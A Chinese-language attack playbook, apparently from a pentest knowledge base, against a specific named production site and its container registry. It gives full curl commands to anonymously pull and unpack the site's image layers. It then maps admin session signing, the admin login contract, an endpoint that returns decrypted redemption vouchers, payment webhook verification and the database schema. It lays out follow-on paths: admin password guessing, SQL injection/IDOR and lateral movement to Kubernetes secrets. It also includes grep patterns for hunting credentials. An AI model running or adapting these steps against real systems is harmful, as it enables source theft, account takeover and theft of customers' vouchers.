# getgpt.homes 生产镜像层源码级审计（匿名 registry 拉层 → 解包 → 契约提取）

## 0. 定位（先看这里，避免重复劳动）

- **入口漏洞**（匿名 Docker Registry v2 → manifest/blob 全量可拉）已由 **kb#28028** `registry-v2-anon-catalog-blob-pull-and-deploy-system-zeroaut` 记录（含 `/v2/` 一击定性、`_catalog`、拉层流水线、写面三态判据、Deploy System 控制面）。**本条不重复该漏洞**。
- 本条只回答三个问题：**① 层里到底是什么；② 怎么读最省事；③ 读不到什么（阴性边界）**。
- 一句话结论：层内是 getgpt.homes **生产站完整可读 TypeScript 源码树**（app/ 21 条 `/api` 路由 handler、`lib/`、`scripts/`、`tests/`，外加 `.next` 服务端 source map），可离线还原后台鉴权/会话签名/口令校验/兑换凭证解密/两套支付回调验签的**精确实现契约**；但镜像与构建产物内**不含真实密钥/DSN** —— 这是源码级信息泄露，不是凭据泄露。

## 1. 前置条件

- registry 匿名可读：`GET /v2/` → 200 + `{}` + `docker-distribution-api-version: registry/2.0`；manifest 与 blob 均 200 且**无 `WWW-Authenticate`**。
- 出网 443；磁盘约 **800MB**（prod + staging 应用层各 ≈394MB / 395MB）。
- **必须直连**：`curl -sk --noproxy '*'`（走本机/平台 mitm 代理会 502 / 000 / TLS EOF）。域名不稳时 `--resolve <host>:443:<INGRESS_IP>` 钉源站。
- 只读纪律：仅 GET；**不 PUT blob、不 push tag、不建仓库**。

## 2. 拉层（本实例坐标，构建轮换后先重取 tags/list）

```bash
REG=registry.codex55.lol
ACCEPT='Accept: application/vnd.docker.distribution.manifest.v2+json'

# 2.1 manifest（prod）
curl -sk --noproxy '*' -H "$ACCEPT" -D manifest.hdr -o manifest.json \
  "https://$REG/v2/getgpt/manifests/sha-d5818796ade2a3e1241cea66578e315c463959c1"
# 期望 200 / 1878B；config.digest=sha256:81240a70...cf729edb (8618B)；layers=8

# 2.2 staging（同 config digest，app 层不同）
curl -sk --noproxy '*' -H "$ACCEPT" -o manifest_staging.json \
  "https://$REG/v2/getgpt-staging/manifests/sha-19f6e897e83306beaa9ed71c18095d7afa98de9c"

# 2.3 先看大小再决定拉哪个（应用层最大，其余多为基础镜像）
jq -r '.config.digest, (.layers[] | "\(.digest) \(.size)")' manifest.json

# 2.4 匿名拉层（本例最大应用层 394,472,638B）
curl -sk --noproxy '*' -o L8_getgpt_app.tar.gz \
  "https://$REG/v2/getgpt/blobs/sha256:9e2a8a8f1cfbed004143b56c86120c1524f187a00e2860d78142f899dc5cd169"

# 2.5 解包
mkdir -p x_prod && tar -xzf L8_getgpt_app.tar.gz -C x_prod && ls x_prod/app
```

判据：`ls x_prod/app` 出现 `app components content lib node_modules public scripts tests .next AGENTS.md CLAUDE.md Dockerfile README.md package.json next.config.ts proxy.ts tsconfig.json`。
prod 与 staging 用 `diff -rq --exclude=node_modules --exclude=.next` 比对，本例仅 13 个文件不同（`content/blog/*`、`app/page.tsx`、`components/LandingNav.tsx`、`tests/*`）→ 两环境共用同一套后端实现。

## 3. 审计点位速查（解包后直接按表读）

| 文件 | 能拿到什么 | 怎么用 |
|---|---|---|
| `lib/auth.ts:14-21` | `sign()=createHmac('sha256', config.sessionSecret).digest('base64url')`；`makeSession = base64url(JSON) + "." + sign(payload)` | 会话是**可验证不可伪造**的两段式（无 secret 无法签）；判死「篡改 cookie 提权」这条 |
| `lib/auth.ts:66` | `requireAdmin()`：读 Cookie **`getgpt_admin`**，`session.kind !== 'admin'` 即抛 `UNAUTHORIZED` | 后台门唯一判据 = 该 Cookie；写扫描/伪造时先盯它 |
| `lib/auth.ts:72-76` | `verifyPassword(input)`：先比 `Buffer.length`，再用 `crypto.timingSafeEqual` | 无时序侧信道可利用；口令只能靠猜，不能靠 timing |
| `lib/config.ts:2` | `need(name)`：env 缺失直接 `throw`（**fail-closed**，无硬编码默认值） | 排除「默认口令/默认密钥」路线 |
| `lib/config.ts` 全量 env 键名 | `DATABASE_URL / ADMIN_PASSWORD / SESSION_SECRET / CARD_ENCRYPTION_KEY / WAFFO_MERCHANT_ID / WAFFO_PRIVATE_KEY / WAFFO_STORE_ID / WAFFO_ENVIRONMENT / BEPUSDT_BASE_URL / BEPUSDT_TOKEN / SMTP_*` | 这张表就是「该去 K8s Secret 取什么」的清单（值不在镜像里） |
| `app/api/admin/login/route.ts` | `POST {password}` → 401 `{error:"密码错误"}` 或 200 `{ok:true}` + `Set-Cookie getgpt_admin; HttpOnly; SameSite=Strict; Secure; Max-Age=28800` | 后台入口契约：单字段 JSON、无验证码、无 CSRF、失败文案唯一 |
| `app/api/admin/orders/route.ts:29-31` | `secrets.rows.map(r => ({id:Number(r.id), value: decryptSecret(r.secret_encrypted), ...}))` | **后台订单详情直接回解密后的兑换凭证明文** ⇒ 拿到后台会话 ≈ 拿到凭证；无需再解 `CARD_ENCRYPTION_KEY` |
| `app/api/webhooks/waffo/route.ts` | `waffo().webhooks.verify(raw, x-waffo-signature, {environment})` + `storeId`/`mode` 双校验 → 错配 403 `MISMATCH` | 回调面结构 oracle；验签在业务前 |
| `node_modules/@waffo/pancake-ts/dist/index.js:1137-1195` | `verifyWebhook`：`parseSignatureHeader(t/v1)` → `DEFAULT_TOLERANCE_MS = 60000` → `createVerify("RSA-SHA256")`；TEST/PROD **公钥 PEM 硬编码（仅公钥）** | 签名格式 + 60s 时间窗确认；**无私钥 ⇒ 无签名伪造回调不成立**（负结论） |
| `lib/bepusdt.ts:41-48` | `epusdtSign = MD5(ASCII 升序 k=v 以 & 拼接 + BEPUSDT_TOKEN)` | 确认算法；token 不在镜像内 ⇒ 同样不能离线伪造（拼接歧义是否可用**未验证，别当结论**） |
| `lib/schema.sql` | `categories / products / product_variants / orders / payments / product_secrets(secret_encrypted, secret_hash, status, order_id) / webhook_events / outbox / api_agents / api_balance_ledger` + 全部 ALTER/索引 | 精确构造 SQLi/IDOR 验证、定位「凭证在哪张表哪一列」 |
| `.next/server/chunks/*.js.map`、`.next/server/chunks/ssr/*.js.map` | 服务端 source map 随镜像发布 | 即使 `app/` 被裁掉，也能从 map 还原服务端源码 |

## 4. 关键契约（可直接抄去构造验证）

```ts
// lib/auth.ts
const sign = (v) => crypto.createHmac('sha256', config.sessionSecret).update(v).digest('base64url');
const makeSession = (s) => `${Buffer.from(JSON.stringify(s)).toString('base64url')}.${sign(payload)}`

export async function requireAdmin() {
  const session = parseSession((await cookies()).get("getgpt_admin")?.value);
  if (session?.kind !== "admin") throw new Error("UNAUTHORIZED");
  return session;
}
export function verifyPassword(input: string) {
  const submitted = Buffer.from(input);
  const expected  = Buffer.from(config.adminPassword);
  return submitted.length === expected.length && crypto.timingSafeEqual(submitted, expected);
}
```

```
// lib/config.ts 的 need()：env 缺失即抛错（无默认值）
// 后台登录：POST /api/admin/login  {"password":"<候选>"}
//   失败 401 {"error":"密码错误"} ；成功 200 {"ok":true} + Set-Cookie getgpt_admin=...
```

审计含义（按优先级）：
1. **后台会话不可伪造**（HMAC-SHA256 + 无默认 secret）→ 后台只能靠口令，口令校验无 timing 侧信道 → 弱凭据验证必须严格控量、以 `200/Set-Cookie` 为唯一成功信号。
2. **后台一旦拿下即等于兑换凭证到手**（`admin/orders` 服务端解密回明文）→ 报告里应把「后台会话」与「兑换凭证」标成同一条链。
3. **两套支付回调都不能离线伪造**（waffo 私钥不在镜像、bepusdt token 不在镜像），但可用其错误码/结构差异做面判定与后续取证。
4. **DB schema 全量可读** → 后续 SQL 注入/IDOR 不必盲猜表名列名。

## 5. 阴性对照（必须做，否则会把源码泄露误报成凭据泄露）

```bash
# 5.1 镜像 config 的 Env（只有非敏感项）
curl -sk --noproxy '*' -o img_config.json \
  "https://$REG/v2/getgpt/blobs/sha256:81240a70731c76df0b6cb90cd1043e102674b4335c1700e4d9cbe988cf729edb"
jq -r '.config.Env[]' img_config.json
# 实测：PATH / NODE_VERSION=20.20.2 / YARN_VERSION=1.22.22 / NODE_ENV=production /
#       NEXT_TELEMETRY_DISABLED=1 / PORT=3001 / HOSTNAME=0.0.0.0 / PUBLIC_SITE_URL=https://<site>

# 5.2 连接串 / 密钥 / 私钥文件
grep -rInaE '(postgres(ql)?|mysql|redis|mongodb)://[^"'"'"' ]{4,}' . \
  --exclude-dir=node_modules --exclude-dir=.next     # 仅 tests 占位值
grep -rInaE '(ADMIN_PASSWORD|SESSION_SECRET|CARD_ENCRYPTION_KEY|WAFFO_PRIVATE_KEY|BEPUSDT_TOKEN)\s*[:=]\s*["'"'"'][^"'"'"']{2,}' .
find . \( -name '.env*' -o -name '*.pem' -o -name '*.key' -o -name 'id_rsa*' \) -print
# 实测：仅 tests/ 下测试占位值；find 为空
```

实测结果（本例）：`config.Env` 只含上述 8 项；连接串唯一命中 `tests/crypto.test.ts` 的 `postgres://unused`；密钥类仅命中 tests 的占位值（`ADMIN_PASSWORD="test"`、`SESSION_SECRET="test-...-enough"`、`CARD_ENCRYPTION_KEY="<REDACTED>"`）；`.env*` / `*.pem` / `*.key` / `id_rsa*` 全部为空。

**结论**：镜像内没有真实凭据；真实值由 K8s Secret 注入（`<app>-env` / `<app>-<pay>-key` / `<app>-bepusdt` 一类），需另找横向路径（见 kb#28028 的 S7）。

## 6. 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| manifest 或 blob 返回 401 + `WWW-Authenticate: Bearer` | registry 已开鉴权，本条不成立；先回 kb#28028 S1 复核 |
| `manifests` 404/400 | 少了 `Accept: application/vnd.docker.distribution.manifest.v2+json`，或 tag 需原样带 `sha-` 前缀 |
| 000 / TLS EOF / 502 | 走了代理；`--noproxy '*'` 直连，必要时 `--resolve` 钉源站 |
| blob 下载卡住 / 磁盘爆 | 先 `-I` 看 `Content-Length`；生产应用层可达数百 MB，只取最大应用层 + config |
| 解包后没有 `app/` | 拉的是基础镜像层（几 KB~几十 MB）；取最大那层（本例 394MB） |
| 只看到 `.next` 没有 TS | 该 tag 关闭了源码发布；退而从 `.next/server/**/*.js.map` 还原服务端源码 |
| 想直接从镜像里捞 `DATABASE_URL`/私钥 | 已证否：见 S5，镜像与构建产物内无真值，取值链在 K8s Secret |
| 想靠伪造 cookie 进后台 | 已证否：HMAC-SHA256 第二段无法离线构造（S4） |
| staging 与 prod 不一致 | 正常：同 config digest、app 层不同，仅 content/landing 等 13 个文件差异 |

## 7. 影响边界（如实写进报告）

- **已实证**：匿名者可完整取得生产与 staging 的后端源码、数据库 schema、admin API 契约、支付回调验签算法、后台解密兑换凭证的代码路径。
- **未实证**：任何真实 `ADMIN_PASSWORD` / `SESSION_SECRET` / `CARD_ENCRYPTION_KEY` / `WAFFO_PRIVATE_KEY` / `DATABASE_URL` 值。
- **证伪条件**：manifest 或任一 blob 在零凭据会话返回 401 + Bearer 挑战；或解包后无 `app/ lib/ .next` 源码树。